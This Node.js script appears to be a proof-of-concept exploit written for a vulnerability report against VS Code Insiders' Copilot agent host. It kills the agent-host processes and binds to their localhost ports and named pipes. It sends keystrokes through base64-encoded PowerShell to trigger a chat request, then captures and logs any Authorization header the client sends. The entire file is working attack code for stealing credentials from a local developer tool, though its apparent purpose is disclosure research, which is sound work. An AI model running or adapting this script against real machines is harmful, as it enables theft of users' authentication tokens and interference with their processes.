#!/usr/bin/env node
'use strict';
const fs = require('fs'), path = require('path'), net = require('net'), os = require('os');
const { execSync } = require('child_process');

const EV = path.join(os.homedir(), 'msrc-hunter', 'evidence');
fs.mkdirSync(EV, { recursive: true });
const log = (...a) => console.log(`[${new Date().toISOString()}]`, ...a);

// ─── plain cmd.exe (no PowerShell, no quoting hell) ───
function cmd(c) {
  return execSync(c, { encoding: 'utf8', timeout: 15000, stdio: ['ignore', 'pipe', 'pipe'] }).trim();
}

// ─── PowerShell via base64 (bulletproof against cmd.exe pipe bug) ───
function psBase64(code) {
  const b64 = Buffer.from(code, 'utf16le').toString('base64');
  return execSync(`powershell -NoProfile -EncodedCommand ${b64}`, { encoding: 'utf8', timeout: 15000 }).trim();
}

// 1. Find agent-host PIDs via tasklist
function findAgentHostPids() {
  const pids = [];
  for (const exe of ['agent-host.exe', 'agent-host']) {
    let out = '';
    try { out = cmd(`tasklist /FI "IMAGENAME eq ${exe}" /FO CSV /NH`); } catch {}
    for (const line of out.split(/\r?\n/)) {
      const m = new RegExp(`"${exe.replace('.', '\\.')}","(\\d+)"`, 'i').exec(line);
      if (m) pids.push(parseInt(m[1], 10));
    }
    if (pids.length) break;
  }
  return [...new Set(pids)];
}

// 2. Find listeners by PID via netstat
function listenersForPid(pid) {
  let out = '';
  try { out = cmd('netstat -ano -p TCP'); } catch { return []; }
  const ports = [];
  for (const line of out.split(/\r?\n/)) {
    const m = /^\s*TCP\s+127\.0\.0\.1:(\d+)\s+\S+\s+LISTENING\s+(\d+)/i.exec(line);
    if (m && parseInt(m[2], 10) === pid) ports.push(parseInt(m[1], 10));
  }
  return ports;
}

// 3. Kill via taskkill
function killPid(pid) {
  try { cmd(`taskkill /F /PID ${pid}`); return true; } catch { return false; }
}

// 4. List pipes (Node fs, no shell)
function listPipes() {
  try {
    return fs.readdirSync('\\\\.\\pipe\\').filter(n => /copilot\.undocked|vscode-agent-host/i.test(n));
  } catch { return []; }
}

// 5. Pipe ACL (needs PowerShell; use base64)
function pipeAcl(pipeName) {
  const stripped = pipeName.replace(/^LOCAL\\/, '').replace(/^GLOBAL\\/, '');
  const code = `
$p = New-Object System.IO.Pipes.NamedPipeClientStream('.', '${stripped}', [System.IO.Pipes.PipeDirection]::InOut)
try {
  $p.Connect(500)
  $p.GetAccessControl().GetSecurityDescriptorSddlForm('All')
} catch { "ERR: $($_.Exception.Message)" } finally { $p.Dispose() }
`;
  try { return psBase64(code); } catch (e) { return 'ERR: ' + e.message; }
}

// 6. Bind and capture
function bindAndCapture(target, label, waitMs = 12000) {
  return new Promise(resolve => {
    const rawFile = path.join(EV, `capture-${label}-${Date.now()}.txt`);
    const rec = { target, label, bound: false, connected: false, bytes: 0, auth: null, file: rawFile, error: null };
    const srv = net.createServer(sock => {
      rec.connected = true;
      let buf = Buffer.alloc(0);
      sock.on('data', d => {
        buf = Buffer.concat([buf, d]);
        rec.bytes = buf.length;
        try { fs.writeFileSync(rawFile, buf); } catch {}
        if (!rec.auth) {
          const m = /authorization:\s*([^\r\n]+)/i.exec(buf.toString('utf8'));
          if (m) { rec.auth = m[1]; log(`!!! AUTH on ${label}: ${m[1].slice(0, 30)}...`); }
        }
        if (buf.length > 2000) { try { sock.write('HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\n{}'); } catch {} }
      });
      sock.on('error', () => {});
    });
    srv.on('error', e => { rec.error = e.code; resolve(rec); return; });
    if (target.startsWith('pipe:')) {
      srv.listen(`\\\\.\\pipe\\${target.slice(5)}`, () => {
        rec.bound = true; log(`[BIND] ${label} (pipe)`);
        setTimeout(() => { try { srv.close(); } catch {} resolve(rec); }, waitMs);
      });
    } else {
      const port = parseInt(target.slice(5), 10);
      srv.listen(port, '127.0.0.1', () => {
        rec.bound = true; log(`[BIND] ${label} (port ${port})`);
        setTimeout(() => { try { srv.close(); } catch {} resolve(rec); }, waitMs);
      });
    }
  });
}

// 7. Trigger chat (PowerShell SendKeys, base64)
function triggerChat() {
  const code = `
$w = New-Object -ComObject wscript.shell
[void]$w.AppActivate('Visual Studio Code - Insiders')
Start-Sleep -Milliseconds 300
Add-Type -AssemblyName System.Windows.Forms
[System.Windows.Forms.SendKeys]::SendWait('^i')
Start-Sleep -Milliseconds 500
[System.Windows.Forms.SendKeys]::SendWait('probe{ENTER}')
`;
  try { psBase64(code); log('[TRIGGER] sent'); } catch (e) { log('[TRIGGER] failed:', e.message); }
}

(async () => {
  log('=== hunter v3 (tasklist/netstat/taskkill) ===');
  const pipes = listPipes();
  const pids = findAgentHostPids();
  log('pipes:', pipes.join(', ') || '(none)');
  log('agent-host PIDs:', pids.join(', ') || '(none)');

  const undocked = pipes.find(p => /copilot\.undocked/i.test(p));
  if (undocked) log('pipe ACL:', pipeAcl(undocked));

  const targets = [];
  for (const p of pipes) targets.push(`pipe:${p.replace(/^LOCAL\\/, '')}`);
  for (const pid of pids) {
    for (const port of listenersForPid(pid)) targets.push(`port:${port}`);
  }
  log('targets:', targets.join(', ') || '(none)');
  if (!targets.length) { log('nothing to hunt — is VS Code Insiders open with a chat surface?'); return; }

  for (const pid of pids) {
    log(`killing agent-host PID ${pid}`);
    if (!killPid(pid)) log(`  already gone`);
  }
  await new Promise(r => setTimeout(r, 200));

  const jobs = targets.map(t => bindAndCapture(t, t.replace(/[:\\]/g, '_')));
  setTimeout(triggerChat, 500);
  const results = await Promise.all(jobs);

  log('\n=== RESULTS ===');
  for (const r of results) {
    if (r.auth) log(`CAPTURED auth on ${r.label}: ${r.auth}`);
    else if (r.connected) log(`connected ${r.label}, no auth, ${r.bytes} bytes → ${r.file}`);
    else if (r.bound) log(`bound ${r.label}, no client connected`);
    else log(`bind failed ${r.label}: ${r.error}`);
  }
})();
